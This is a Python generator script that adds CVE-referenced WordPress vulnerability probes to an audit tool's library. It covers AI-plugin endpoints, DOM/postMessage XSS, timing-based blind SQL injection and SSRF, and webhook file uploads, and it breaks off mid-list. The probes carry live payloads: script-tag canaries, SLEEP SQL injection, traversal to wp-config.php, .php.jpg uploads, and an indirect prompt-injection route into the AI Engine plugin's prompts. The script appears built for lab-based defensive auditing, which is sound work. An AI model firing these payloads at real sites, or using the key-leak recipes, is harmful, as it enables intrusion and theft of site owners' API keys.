#!/usr/bin/env python3
"""Add hand-curated CVE-anchored probes to the probe library.

Covers the AI-endpoint, DOM/postMessage, timing, webhook and
email/session vectors. Every probe carries its CVE provenance
(``cve_id`` / ``cve_ids``) and uses only endpoints, parameters,
actions or shortcodes named in that CVE's description — or, where the
CVE names a PHP handler function instead of an action, the action
derived from it by the WordPress naming convention, flagged in
``notes`` as "derived from the CVE-named function; verify in source".

Probes that curl cannot prove are marked ``evaluation``:
  "browser" — DOM XSS / postMessage: needs a browser/JS evaluation.
  "manual"  — multi-step flows (session fixation, prototype
              pollution): curl can only fetch the page, not prove it.
Probes whose impact marker is a session cookie use
``marker_scope: "headers"`` (the marker is matched against the
response headers, not the body).

Guard-pattern probes (expected 401/403, no vulnerable_marker) test
whether a low role is refused at all; a 200 means the endpoint is
reachable and the auditor must confirm the impact manually — they
never claim CONFIRMED on their own.

Usage: python3 scripts/gen_new_probes.py
Appends to data/probe_library.json (the plain file, generated from
the shipped .b64 snapshot). Idempotent: skips ids already present.
Then run scripts/gen_probe_controls.py and scripts/regen_snapshots.py.
"""
import json
import os
import sys

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
LIB_PATH = os.path.join(ROOT, "data", "probe_library.json")

SCOPE_NOTE = ("Unauthenticated/Subscriber/Customer roles \u2014 in "
              "standard Patchstack scope.")
OUT_OF_SCOPE_NOTE = ("Requires a Contributor+ role \u2014 only in scope "
                     "if the plugin is confirmed mVDP; otherwise it "
                     "MUST NOT enter a submittable draft.")

# Class-default CVSS vectors (same convention as the v2 CVE-mining
# generator: the vector is the class default, not the CVE's exact
# vector — the CVE ID is the provenance, the score is the CVE's).
AI_UNAUTH = "AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N"
AI_SUB = "AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:L/A:N"
XSS_DOM = "AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N"
XSS_DOM_SUB = "AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N"


def _probe(pid, title, cls, vector_id, role, method, url, cvss, notes,
            cve_id, cwe=None, data=None, headers=None, expected_status=200,
            expected_marker=None, vulnerable_marker=None, scope="in-scope",
            evaluation=None, marker_scope=None, timing_threshold_ms=None):
    probe = {
        "auth": "none" if role == "unauthenticated" else "cookie:" + role,
        "class": cls,
        "cve_id": cve_id,
        "cve_ids": [cve_id],
        "cvss_vector": cvss,
        "id": pid,
        "method": method,
        "notes": notes,
        "role": role,
        "scope": scope,
        "scope_note": (SCOPE_NOTE if scope == "in-scope"
                       else OUT_OF_SCOPE_NOTE),
        "source": "cve-mined",
        "title": title,
        "url_template": url,
        "vector_id": vector_id,
    }
    if cwe:
        probe["cwe"] = cwe
    if data is not None:
        probe["data"] = data
    if headers:
        probe["headers"] = headers
    probe["expected_status"] = expected_status
    if expected_marker:
        probe["expected_marker"] = expected_marker
    if vulnerable_marker:
        probe["vulnerable_marker"] = vulnerable_marker
    if evaluation:
        probe["evaluation"] = evaluation
    if marker_scope:
        probe["marker_scope"] = marker_scope
    if timing_threshold_ms:
        probe["timing_threshold_ms"] = timing_threshold_ms
    return probe


JSON_HEADERS = ["Content-Type: application/json"]

NEW_PROBES = [
    # ------------------------------------------------------------------
    # AI endpoints
    # ------------------------------------------------------------------
    _probe(
        "cve-2026-96561-ai-engine-prompt-injection",
        "[AI Engine] Indirect prompt injection via the chat submit endpoint",
        "ai-endpoint", "ai-prompt-injection", "unauthenticated", "POST",
        "{lab}/wp-json/mwai-ui/v1/chats/submit", AI_UNAUTH,
        "CVE-2026-96561 (AI Engine <= 3.8.0, CWE-1427 indirect prompt "
        "injection): the server-parameter denylist in chat_submit "
        "strips only exact key names such as 'model' while "
        "convert_keys() later canonicalizes 'model_' back to 'model', "
        "so an unauthenticated caller can place an attacker-controlled "
        "string into $query->model; the exception message embeds it "
        "raw, it is written to the PHP error log, and the Advisor task "
        "appends that content verbatim to the AI prompt. This probe "
        "sends the 'model_' value with a canary: if the canary is "
        "reflected in the response, the injection entry point is open. "
        "Full proof needs the Advisor dashboard widget check (the "
        "stored 'title'/'description' render unescaped there).",
        "CVE-2026-96561", cwe="CWE-1427",
        data='{"model_": "WP-AUDIT-CANARY-AI\\r\\nINJECTED", '
             '"prompt": "wp-audit test"}',
        headers=JSON_HEADERS,
        vulnerable_marker="WP-AUDIT-CANARY-AI"),
    _probe(
        "cve-2026-9109-gptranslate-stored-xss",
        "[GPTranslate] Stored XSS via the REST translation endpoint",
        "ai-endpoint", "ai-endpoint", "unauthenticated", "POST",
        "{lab}/wp-json/gptranslate/v1/request", AI_UNAUTH,
        "CVE-2026-9109 (GPTranslate <= 2.31): Stored XSS via REST API "
        "Translation Storage — an unauthenticated caller can store a "
        "malicious translation payload that executes for any visitor. "
        "The deterministically derived API key (sha256 of the site URL) "
        "is printed in the HTML source of every page via the "
        "gptApiKey JavaScript variable, so no precondition is needed. "
        "This probe submits a canary payload to the translation "
        "endpoint; a second GET of a translated page must show the "
        "canary raw to prove storage.",
        "CVE-2026-9109", cwe="CWE-79",
        data='{"text": "<script>alert(\'WP-AUDIT-CANARY-AI\')</script>"}',
        headers=JSON_HEADERS,
        vulnerable_marker="WP-AUDIT-CANARY-AI"),
    _probe(
        "cve-2026-89278-gptranslate-key-exposure",
        "[GPTranslate] AI provider API key exposed on every public page",
        "ai-endpoint", "ai-tool-abuse", "unauthenticated", "GET",
        "{lab}/", AI_UNAUTH,
        "CVE-2026-89278 (GPTranslate <= 2.34.6): Sensitive Information "
        "Exposure via enqueue_frontend_scripts — the plaintext "
        "third-party AI provider API key (OpenAI, DeepL, xAI/Grok, "
        "Gemini, Claude, Google Cloud Translation) is extractable by "
        "fetching any public page and applying the inverse "
        "transformation bundled in the plugin's own public JavaScript "
        "asset. This probe only detects the exposure surface (the "
        "gptApiKey variable in the page source); recovering the key "
        "needs the inverse transform from that JS asset, done manually.",
        "CVE-2026-89278", cwe="CWE-200",
        vulnerable_marker="gptApiKey"),
    _probe(
        "cve-2026-6639-aiwu-task-key",
        "[AIWU] Unauthenticated task lookup leaks the OpenAI API key",
        "ai-endpoint", "ai-tool-abuse", "unauthenticated", "POST",
        "{lab}/wp-admin/admin-ajax.php", AI_UNAUTH,
        "CVE-2026-6639 (AI Chatbot & Workflow Automation by AIWU "
        "<= 1.4.6): Sensitive Information Exposure via "
        "getCurrentTaskResults() — accessible without authentication "
        "or authorization (all AJAX actions are registered with "
        "wp_ajax_nopriv_ hooks), and task parameters — including the "
        "OpenAI API key in plaintext, AI prompts and model config — "
        "are returned in the JSON response. Sequential task IDs can "
        "be enumerated. The AJAX action name is derived from the "
        "CVE-named method (getCurrentTaskResults -> "
        "get_current_task_results); verify it against the plugin "
        "source before relying on it.",
        "CVE-2026-6639", cwe="CWE-862",
        data="action=get_current_task_results&task=1",
        vulnerable_marker="sk-"),
    _probe(
        "cve-2026-1336-ays-api-key",
        "[AYS AI ChatBot] Unauthenticated read of the ChatGPT API key",
        "ai-endpoint", "ai-tool-abuse", "unauthenticated", "POST",
        "{lab}/wp-admin/admin-ajax.php", AI_UNAUTH,
        "CVE-2026-1336 (AI ChatBot with ChatGPT and Content Generator "
        "by AYS <= 2.7.5): missing capability checks on store_data() "
        "and get_chatgpt_api_key() let unauthenticated attackers view, "
        "modify or delete the plugin's ChatGPT API key. The AJAX "
        "action name is derived from the CVE-named function "
        "(get_chatgpt_api_key); verify it against the plugin source "
        "before relying on it.",
        "CVE-2026-1336", cwe="CWE-284",
        data="action=get_chatgpt_api_key",
        vulnerable_marker="sk-"),
    _probe(
        "cve-2026-6393-betterdocs-openai-quota",
        "[BetterDocs] Subscriber triggers paid OpenAI calls",
        "ai-endpoint", "ai-tool-abuse", "subscriber", "POST",
        "{lab}/wp-admin/admin-ajax.php", AI_SUB,
        "CVE-2026-6393 (BetterDocs <= 4.3.11): missing capability "
        "check in generate_openai_content_callback() — it relies "
        "solely on a nonce, not on permissions — so a subscriber can "
        "trigger OpenAI API calls using the site's configured API key "
        "with arbitrary prompts, consuming the site owner's paid AI "
        "quota. The AJAX action name is derived from the CVE-named "
        "callback (generate_openai_content_callback -> "
        "generate_openai_content); verify it against the plugin "
        "source. Guard probe: a 401/403 means the endpoint refuses "
        "the low role; a 200 means it answers and the auditor must "
        "confirm a real OpenAI call (cost) happened.",
        "CVE-2026-6393", cwe="CWE-862",
        data="action=generate_openai_content&prompt=wp-audit+test",
        expected_status=401),
    _probe(
        "cve-2025-5018-hive-ai-settings",
        "[Hive Support] Subscriber reads/overwrites the OpenAI API key",
        "ai-endpoint", "ai-tool-abuse", "subscriber", "POST",
        "{lab}/wp-admin/admin-ajax.php", AI_SUB,
        "CVE-2025-5018 (Hive Support <= 1.2.5): missing capability "
        "check on hs_update_ai_chat_settings() lets a subscriber read "
        "and overwrite the site's OpenAI API key and AI-chat prompts. "
        "The AJAX action name is derived from the CVE-named function "
        "(hs_update_ai_chat_settings); verify it against the plugin "
        "source. Guard probe: a 401/403 means the endpoint refuses "
        "the low role; a 200 means it answers and the auditor must "
        "confirm the settings actually changed.",
        "CVE-2025-5018", cwe="CWE-862",
        data="action=hs_update_ai_chat_settings",
        expected_status=401),
    _probe(
        "cve-2025-12360-rtafar-openai",
        "[Better Find and Replace] Subscriber triggers OpenAI usage",
        "ai-endpoint", "ai-tool-abuse", "subscriber", "POST",
        "{lab}/wp-admin/admin-ajax.php", AI_SUB,
        "CVE-2025-12360 (Better Find and Replace <= 1.7.7): missing "
        "capability check on rtafar_ajax() lets a subscriber trigger "
        "OpenAI API key usage, consuming quota and incurring cost. "
        "The AJAX action name is derived from the CVE-named function "
        "(rtafar_ajax); verify it against the plugin source. Guard "
        "probe: a 401/403 means the endpoint refuses the low role; a "
        "200 means it answers and the auditor must confirm a real "
        "OpenAI call happened.",
        "CVE-2025-12360", cwe="CWE-285",
        data="action=rtafar_ajax",
        expected_status=401),
    _probe(
        "cve-2024-12471-post-saint-upload",
        "[Post Saint] Subscriber uploads arbitrary files via the AI image action",
        "ai-endpoint", "ai-endpoint", "subscriber", "POST",
        "{lab}/wp-admin/admin-ajax.php", AI_SUB,
        "CVE-2024-12471 (Post Saint <= 1.3.1): arbitrary file uploads "
        "due to a missing capability check and file type validation "
        "on the add_image_to_library AJAX action — a subscriber can "
        "upload arbitrary files that make remote code execution "
        "possible. Guard probe: a 403 means the handler refuses the "
        "low role. Full proof needs a real multipart upload (a file "
        "part, not a filename parameter) and a check whether the file "
        "reaches execution — do that manually.",
        "CVE-2024-12471", cwe="CWE-94",
        data="action=add_image_to_library&filename=test.php.jpg",
        expected_status=403),
    _probe(
        "cve-2024-12473-ai-scribe-sqli",
        "[AI Scribe] SQL injection via the article shortcode template_id",
        "ai-endpoint", "ai-endpoint", "contributor", "GET",
        "{lab}/?p={post_id}",
        "AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2024-12473 (AI Scribe <= 2.5): SQL Injection via the "
        "'template_id' parameter of the 'article_builder_generate_data' "
        "shortcode — a contributor can append SQL queries and extract "
        "sensitive data. Needs a fixture post containing the shortcode "
        "with a SLEEP payload in template_id, then GET the post page; "
        "a SQL error in the body = proof. Contributor role: only in "
        "scope if the plugin is confirmed mVDP.",
        "CVE-2024-12473", cwe="CWE-89",
        scope="out-of-scope-mvdp-only",
        vulnerable_marker="You have an error in your SQL syntax"),
    _probe(
        "cve-2023-5241-ai-chatbot-traversal",
        "[AI ChatBot] Subscriber traversal appends PHP to any file",
        "ai-endpoint", "ai-endpoint", "subscriber", "POST",
        "{lab}/wp-admin/admin-ajax.php", AI_SUB,
        "CVE-2023-5241 (AI ChatBot <= 4.8.9 and 4.9.2): Directory "
        "Traversal via the qcld_openai_upload_pagetraining_file "
        "function — a subscriber can append \"<?php\" to any existing "
        "file, causing denial of service on critical files such as "
        "wp-config.php. The AJAX action name is derived from the "
        "CVE-named function; the request parameter holding the file "
        "path is not named in the CVE and must be confirmed from "
        "qcld-bot-openai.php before relying on this probe. Guard "
        "probe: a 403 means the handler refuses the low role.",
        "CVE-2023-5241", cwe="CWE-22",
        data="action=qcld_openai_upload_pagetraining_file"
             "&file=..%2F..%2F..%2Fwp-config.php",
        expected_status=403),
    _probe(
        "cve-2024-0451-ai-chatbot-file-list",
        "[AI ChatBot] Subscriber lists files in the linked OpenAI account",
        "ai-endpoint", "ai-endpoint", "subscriber", "POST",
        "{lab}/wp-admin/admin-ajax.php", AI_SUB,
        "CVE-2024-0451 (AI ChatBot <= 5.3.4): missing capability check "
        "on openai_file_list_callback() lets a subscriber list files "
        "in a linked OpenAI account. The AJAX action name is derived "
        "from the CVE-named callback (openai_file_list_callback -> "
        "openai_file_list); verify it against the plugin source. "
        "Guard probe: a 401/403 means the endpoint refuses the low "
        "role; a 200 means it answers and the auditor must confirm "
        "the file list is real OpenAI data.",
        "CVE-2024-0451", cwe="CWE-284",
        data="action=openai_file_list",
        expected_status=401),
    _probe(
        "cve-2024-0452-ai-chatbot-file-upload",
        "[AI ChatBot] Subscriber uploads files to the linked OpenAI account",
        "ai-endpoint", "ai-endpoint", "subscriber", "POST",
        "{lab}/wp-admin/admin-ajax.php", AI_SUB,
        "CVE-2024-0452 (AI ChatBot <= 5.3.4): missing capability check "
        "on openai_file_upload_callback() lets a subscriber upload "
        "files to a linked OpenAI account. The AJAX action name is "
        "derived from the CVE-named callback "
        "(openai_file_upload_callback -> openai_file_upload); verify "
        "it against the plugin source. Guard probe: a 401/403 means "
        "the endpoint refuses the low role.",
        "CVE-2024-0452", cwe="CWE-284",
        data="action=openai_file_upload",
        expected_status=401),
    _probe(
        "cve-2024-0453-ai-chatbot-file-delete",
        "[AI ChatBot] Subscriber deletes files from the linked OpenAI account",
        "ai-endpoint", "ai-endpoint", "subscriber", "POST",
        "{lab}/wp-admin/admin-ajax.php", AI_SUB,
        "CVE-2024-0453 (AI ChatBot <= 5.3.4): missing capability check "
        "on openai_file_delete_callback() lets a subscriber delete "
        "files from a linked OpenAI account. The AJAX action name is "
        "derived from the CVE-named callback "
        "(openai_file_delete_callback -> openai_file_delete); verify "
        "it against the plugin source. Guard probe: a 401/403 means "
        "the endpoint refuses the low role.",
        "CVE-2024-0453", cwe="CWE-284",
        data="action=openai_file_delete",
        expected_status=401),
    _probe(
        "cve-2025-11504-quickcreator-key",
        "[Quickcreator] API key readable from a public plugin file",
        "ai-endpoint", "ai-tool-abuse", "unauthenticated", "GET",
        "{lab}/wp-content/plugins/quickcreator/dupasrala.txt", AI_UNAUTH,
        "CVE-2025-11504 (Quickcreator 0.0.9-0.1.17): Sensitive "
        "Information Exposure through "
        "/wp-content/plugins/quickcreator/dupasrala.txt — an "
        "unauthenticated attacker can view the plugin's API key and "
        "use it to create posts and inject XSS payloads. The probe "
        "GETs the file and looks for an OpenAI-style key.",
        "CVE-2025-11504", cwe="CWE-532",
        vulnerable_marker="sk-"),
    _probe(
        "cve-2025-6206-aiomatic-upload",
        "[Aiomatic] Subscriber uploads arbitrary files via the image editor",
        "ai-endpoint", "ai-endpoint", "subscriber", "POST",
        "{lab}/wp-admin/admin-ajax.php", AI_SUB,
        "CVE-2025-6206 (Aiomatic <= 2.5.0): arbitrary file uploads "
        "due to missing file type validation in "
        "aiomatic_image_editor_ajax_submit() — a subscriber can upload "
        "arbitrary files that may make remote code execution possible. "
        "Exploitation needs a value entered for the Stability.AI API "
        "key (the value can be arbitrary). The AJAX action name is "
        "derived from the CVE-named function; verify it against the "
        "plugin source. Guard probe: a 403 means the handler refuses "
        "the low role. Full proof needs a real multipart upload.",
        "CVE-2025-6206", cwe="CWE-434",
        data="action=aiomatic_image_editor_ajax_submit"
             "&filename=test.php.jpg",
        expected_status=403),
    _probe(
        "cve-2025-12113-atgai-delete-key",
        "[Alt Text Generator AI] Subscriber deletes the site API key",
        "ai-endpoint", "ai-tool-abuse", "subscriber", "POST",
        "{lab}/wp-admin/admin-ajax.php", AI_SUB,
        "CVE-2025-12113 (Alt Text Generator AI <= 1.8.3): missing "
        "capability check on atgai_delete_api_key() lets a subscriber "
        "delete the API key connected to the site. The AJAX action "
        "name is derived from the CVE-named function "
        "(atgai_delete_api_key); verify it against the plugin source. "
        "Guard probe: a 401/403 means the endpoint refuses the low "
        "role; a 200 means it answers and the auditor must confirm "
        "the key was actually deleted.",
        "CVE-2025-12113", cwe="CWE-862",
        data="action=atgai_delete_api_key",
        expected_status=401),
    # ------------------------------------------------------------------
    # DOM / postMessage
    # ------------------------------------------------------------------
    _probe(
        "cve-2022-29455-elementor-lightbox-dom",
        "[Elementor] DOM XSS via lightbox videoType/onError parameters",
        "dom-xss", "dom-hash-xss", "unauthenticated", "GET",
        "{lab}/?p={post_id}&videoType=WP-AUDIT-CANARY-DOM"
        "&onError=WP-AUDIT-CANARY-DOM", XSS_DOM,
        "CVE-2022-29455 (Elementor <= 3.5.5): Unauthenticated "
        "DOM-based Reflected XSS via the 'videoType' and 'onError' "
        "parameters in the lightbox module. A curl probe only "
        "confirms the page and its script load; full proof needs a "
        "browser: open the page with a payload in those parameters "
        "and check whether the lightbox sink executes it. This probe "
        "never claims CONFIRMED from curl alone.",
        "CVE-2022-29455", cwe="CWE-79",
        evaluation="browser"),
    _probe(
        "cve-2024-1038-beaver-builder-dom",
        "[Beaver Builder] DOM XSS via the playground parameter",
        "dom-xss", "dom-hash-xss", "unauthenticated", "GET",
        "{lab}/?playground.wordpress.net=WP-AUDIT-CANARY-DOM", XSS_DOM,
        "CVE-2024-1038 (Beaver Builder <= 2.7.4.2): DOM-Based "
        "Reflected XSS via a 'playground.wordpress.net' parameter. A "
        "curl probe only confirms the page loads; full proof needs a "
        "browser: open the page with a payload in that parameter and "
        "check whether the DOM sink executes it. This probe never "
        "claims CONFIRMED from curl alone.",
        "CVE-2024-1038", cwe="CWE-79",
        evaluation="browser"),
    _probe(
        "cve-2025-5062-woocommerce-postmessage",
        "[WooCommerce] PostMessage XSS on the customize-store page",
        "dom-xss", "dom-postmessage-token", "unauthenticated", "GET",
        "{lab}/wp-admin/admin.php?page=wc-admin&path=%2Fcustomize-store",
        XSS_DOM,
        "CVE-2025-5062 (WooCommerce <= 9.4.2): PostMessage-Based XSS "
        "via the 'customize-store' page — insufficient sanitization "
        "of PostMessage data lets an unauthenticated attacker inject "
        "scripts. A curl probe only confirms the page loads; full "
        "proof needs a browser: post a crafted message to the page "
        "from another origin and check whether it executes. This "
        "probe never claims CONFIRMED from curl alone.",
        "CVE-2025-5062", cwe="CWE-79",
        evaluation="browser"),
    _probe(
        "cve-2025-5096-tablepress-dom",
        "[TablePress] Stored DOM XSS via table data attributes",
        "dom-xss", "dom-hash-xss", "contributor", "GET",
        "{lab}/?p={post_id}", XSS_DOM_SUB,
        "CVE-2025-5096 (TablePress <= 3.1.2): DOM-Based Stored XSS via "
        "the 'data-caption', 'data-s-content-padding', 'data-s-title' "
        "and 'data-footer' data-attributes — a contributor can inject "
        "scripts that execute for any visitor. Needs a fixture post "
        "containing a TablePress table with a payload in one of those "
        "attributes, then GET the page. A curl probe only confirms the "
        "page and its script load; full proof needs a browser. "
        "Contributor role: only in scope if the plugin is confirmed "
        "mVDP.",
        "CVE-2025-5096", cwe="CWE-79",
        scope="out-of-scope-mvdp-only",
        evaluation="browser"),
    _probe(
        "cve-2020-28707-stockdio-postmessage",
        "[Stockdio] postMessage origin not validated, eval sink",
        "dom-xss", "dom-postmessage-token", "unauthenticated", "GET",
        "{lab}/wp-content/plugins/stockdio-historical-chart/assets/"
        "stockdio_chart_historical-wp.js", XSS_DOM,
        "CVE-2020-28707 (Stockdio Historical Chart < 2.8.1): XSS via "
        "stockdio_chart_historical-wp.js — the origin of a postMessage "
        "event is not validated, and stockdio_eventer passes "
        "data.method to eval(). This probe only confirms the "
        "vulnerable script is served (the stockdio_eventer function "
        "is present); full proof needs a browser: open the chart page "
        "from another origin, post a message with a crafted method, "
        "and check whether it executes. This probe never claims "
        "CONFIRMED from curl alone.",
        "CVE-2020-28707", cwe="CWE-79",
        vulnerable_marker="stockdio_eventer",
        evaluation="browser"),
    _probe(
        "cve-2025-5314-dear-flipbook-dom",
        "[Dear Flipbook] DOM XSS via the pdf-source parameter",
        "dom-xss", "dom-hash-xss", "unauthenticated", "GET",
        "{lab}/?p={post_id}&pdf-source=WP-AUDIT-CANARY-DOM", XSS_DOM,
        "CVE-2025-5314 (Dear Flipbook <= 2.3.65): DOM-Based Reflected "
        "XSS via the 'pdf-source' parameter. Needs a fixture post "
        "with the flipbook viewer. A curl probe only confirms the "
        "page loads; full proof needs a browser: open the page with a "
        "payload in pdf-source and check whether the DOM sink "
        "executes it. This probe never claims CONFIRMED from curl "
        "alone.",
        "CVE-2025-5314", cwe="CWE-79",
        evaluation="browser"),
    _probe(
        "cve-2024-13156-html5-video-dom",
        "[HTML5 Video Player] Stored DOM XSS via the heading parameter",
        "dom-xss", "dom-hash-xss", "contributor", "GET",
        "{lab}/?p={post_id}", XSS_DOM_SUB,
        "CVE-2024-13156 (HTML5 Video Player <= 2.5.35): DOM-Based "
        "Stored XSS via the 'heading' parameter — a contributor can "
        "inject scripts that execute for any visitor. Needs a fixture "
        "post with the video player block and a payload in heading. "
        "A curl probe only confirms the page loads; full proof needs "
        "a browser. Contributor role: only in scope if the plugin is "
        "confirmed mVDP.",
        "CVE-2024-13156", cwe="CWE-79",
        scope="out-of-scope-mvdp-only",
        evaluation="browser"),
    _probe(
        "cve-2025-0321-elementskit-dom",
        "[ElementsKit] Stored DOM XSS via the url parameter",
        "dom-xss", "dom-hash-xss", "contributor", "GET",
        "{lab}/?p={post_id}", XSS_DOM_SUB,
        "CVE-2025-0321 (ElementsKit Pro <= 3.7.8): DOM-Based Stored "
        "XSS via the 'url' parameter — a contributor can inject "
        "scripts that execute for any visitor. Needs a fixture post "
        "with the affected widget and a payload in url. A curl probe "
        "only confirms the page loads; full proof needs a browser. "
        "Contributor role: only in scope if the plugin is confirmed "
        "mVDP.",
        "CVE-2025-0321", cwe="CWE-79",
        scope="out-of-scope-mvdp-only",
        evaluation="browser"),
    _probe(
        "cve-2024-4334-supreme-modules-dom",
        "[Supreme Modules Lite] DOM XSS via the typing_cursor parameter",
        "dom-xss", "dom-hash-xss", "contributor", "GET",
        "{lab}/?p={post_id}", XSS_DOM_SUB,
        "CVE-2024-4334 (Supreme Modules Lite <= 2.5.3): DOM-Based "
        "XSS via the 'typing_cursor' parameter. Needs a fixture post "
        "with the affected module and a payload in typing_cursor. A "
        "curl probe only confirms the page loads; full proof needs a "
        "browser. Contributor role: only in scope if the plugin is "
        "confirmed mVDP.",
        "CVE-2024-4334", cwe="CWE-79",
        scope="out-of-scope-mvdp-only",
        evaluation="browser"),
    _probe(
        "cve-2025-1261-ht-mega-dom",
        "[HT Mega] Stored DOM XSS via the Countdown widget",
        "dom-xss", "dom-hash-xss", "contributor", "GET",
        "{lab}/?p={post_id}", XSS_DOM_SUB,
        "CVE-2025-1261 (HT Mega <= 2.8.2): DOM-Based Stored XSS via "
        "the Countdown widget — a contributor can inject scripts that "
        "execute for any visitor. Needs a fixture post with the "
        "Countdown widget and a payload in its attributes. A curl "
        "probe only confirms the page loads; full proof needs a "
        "browser. Contributor role: only in scope if the plugin is "
        "confirmed mVDP.",
        "CVE-2025-1261", cwe="CWE-79",
        scope="out-of-scope-mvdp-only",
        evaluation="browser"),
    _probe(
        "dom-postmessage-origin",
        "postMessage listener without an origin check (template)",
        "dom-xss", "dom-postmessage-token", "unauthenticated", "GET",
        "{lab}/?p={post_id}", XSS_DOM,
        "Template for the postMessage-origin class. Provenance: "
        "CVE-2025-12064 (WP2Social Auto Publish <= 2.4.7), "
        "CVE-2025-12076 (Social Media Auto Publish <= 3.6.5), "
        "CVE-2025-12077 (WP to LinkedIn Auto Publish <= 1.9.8), "
        "CVE-2025-12078 (ArtiBot Free Chat Bot <= 1.1.7), "
        "CVE-2025-12079 (WP Twitter Auto Publish <= 1.7.4) — all "
        "Reflected XSS via PostMessage in auto-publish plugins — and "
        "CVE-2024-10858 (Jetpack < 14.1 postMessage origin bypass, "
        "WordPress.com-hosted sites only). Replace the URL with the "
        "target plugin's page that registers the listener, then in a "
        "browser post a crafted message from another origin and check "
        "whether it executes. This probe never claims CONFIRMED from "
        "curl alone.",
        "CVE-2025-12064", cwe="CWE-79",
        evaluation="browser"),
    _probe(
        "dom-prototype-pollution",
        "Prototype pollution in a plugin script (manual check)",
        "dom-xss", "dom-postmessage-token", "unauthenticated", "GET",
        "{lab}/?p={post_id}", XSS_DOM,
        "Manual check for the prototype-pollution class. Provenance: "
        "CVE-2023-3186 (Popup by Supsystic < 1.10.19: prototype "
        "pollution lets an attacker inject arbitrary properties into "
        "Object.prototype, leading to XSS). No single request proves "
        "it: in a browser, feed a __proto__ payload through the "
        "plugin's options merge (settings, popup config) and check "
        "whether Object.prototype gains the property. This probe only "
        "fetches the page; it never claims CONFIRMED from curl alone.",
        "CVE-2023-3186",
        evaluation="manual"),
    _probe(
        "dom-post-param",
        "DOM XSS via a POST parameter reflected into a sink (template)",
        "dom-xss", "dom-hash-xss", "unauthenticated", "POST",
        "{lab}/wp-admin/admin-ajax.php", XSS_DOM,
        "Template for the POST-parameter DOM XSS class. Provenance: "
        "CVE-2025-15380 (NotificationX <= 3.2.0: DOM-Based XSS via "
        "the 'nx-preview' POST parameter — a malicious page "
        "auto-submits a form to the vulnerable site). Replace the URL "
        "and action with the target's preview handler. A curl probe "
        "only confirms the endpoint answers; full proof needs a "
        "browser: submit the form with a payload and check whether "
        "the DOM sink executes it. This probe never claims CONFIRMED "
        "from curl alone.",
        "CVE-2025-15380", cwe="CWE-79",
        data="nx-preview=%3Cscript%3Ealert%28%27WP-AUDIT-CANARY-DOM"
             "%27%29%3C%2Fscript%3E",
        evaluation="browser"),
    # ------------------------------------------------------------------
    # Timing (blind detection with a control baseline)
    # ------------------------------------------------------------------
    _probe(
        "cve-2021-24199-wdtable-time-sqli",
        "[wpDataTables] Blind SQL injection via the get_wdtable action",
        "timing-blind", "timing-oracle", "subscriber", "POST",
        "{lab}/wp-admin/admin-ajax.php",
        "AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2021-24199 (wpDataTables premium < 3.4.2): Boolean-based "
        "blind SQL Injection in the table list page on the endpoint "
        "/wp-admin/admin-ajax.php?action=get_wdtable&table_id=1, via "
        "the 'start' HTTP POST parameter — a low-privilege "
        "authenticated user can access all database data. The probe "
        "sends a SLEEP(5) payload in 'start' (timing makes the blind "
        "injection observable in one request) and compares the "
        "response time against the negative control (start=0, "
        "benign): the verdict is CONFIRMED only when the delay "
        "exceeds timing_threshold_ms. Lab-only: SLEEP payloads are "
        "read-only delays, never data destruction.",
        "CVE-2021-24199", cwe="CWE-89",
        data="action=get_wdtable&table_id=1"
             "&start=1%27%20AND%20SLEEP%285%29--%20",
        timing_threshold_ms=4000),
    _probe(
        "cve-2026-4361-divi-timing-oracle",
        "[Divi] Blind SSRF timing oracle in the video oEmbed thumbnail",
        "timing-blind", "timing-oracle", "contributor", "GET",
        "{lab}/wp-json/oembed/1.0/embed?url=http%3A%2F%2F10.255.255.1"
        "%2Fslow",
        "AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:L/A:N",
        "CVE-2026-4361 (Divi <= 4.27.6): SSRF via "
        "et_pb_set_video_oembed_thumbnail_resolution() using "
        "wp_remote_get() instead of wp_safe_remote_get() — requests "
        "to private/reserved IP ranges are not restricted. The "
        "response body is not returned (blind SSRF), but two oracles "
        "exist: a status oracle (the returned URL string differs by "
        "target HTTP status) and a timing oracle (response time "
        "varies by target reachability). This probe requests the "
        "oEmbed proxy with an unroutable target and compares the time "
        "against the negative control (a fast public URL): the "
        "verdict is CONFIRMED only when the delay exceeds "
        "timing_threshold_ms. Contributor role: only in scope if the "
        "plugin is confirmed mVDP.",
        "CVE-2026-4361", cwe="CWE-918",
        scope="out-of-scope-mvdp-only",
        timing_threshold_ms=2000),
    _probe(
        "timing-blind-sqli",
        "Time-based blind SQL injection via SLEEP (template)",
        "timing-blind", "timing-oracle", "unauthenticated", "GET",
        "{lab}/?wp_audit_timing=1%27%20AND%20SLEEP%285%29--%20",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "Template for time-based blind SQL injection, in the same "
        "style as sqli-error: replace the parameter with the target "
        "plugin's parameter that goes into a query. The probe sends "
        "a SLEEP(5) payload and compares the response time against "
        "the negative control (plain value): the verdict is CONFIRMED "
        "only when the delay exceeds timing_threshold_ms. Lab-only: "
        "SLEEP payloads are read-only delays. Provenance: the "
        "time-based class is established by CVE-2021-24199 "
        "(get_wdtable) and CVE-2025-5487 (AutomatorWP "
        "field_conditions, endpoint not named in the CVE).",
        "CVE-2021-24199", cwe="CWE-89",
        timing_threshold_ms=4000),
    # ------------------------------------------------------------------
    # Webhooks (own vector class, distinct from plain SSRF)
    # ------------------------------------------------------------------
    _probe(
        "cve-2025-7441-storychief-webhook",
        "[StoryChief] Unauthenticated file upload via the webhook route",
        "webhook", "webhook-incoming-auth", "unauthenticated", "POST",
        "{lab}/wp-json/storychief/webhook",
        "AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "CVE-2025-7441 (StoryChief <= 1.0.42): arbitrary file uploads "
        "through the /wp-json/storychief/webhook REST endpoint — no "
        "filetype validation — so an unauthenticated attacker can "
        "upload arbitrary files that make remote code execution "
        "possible. Guard probe: a 403 means the route refuses the "
        "call. Full proof needs a real multipart upload and a check "
        "whether the file reaches execution — do that manually.",
        "CVE-2025-7441", cwe="CWE-434",
        data="action=storychief_webhook&filename=test.php.jpg",
        expected_status=403),
    _probe(
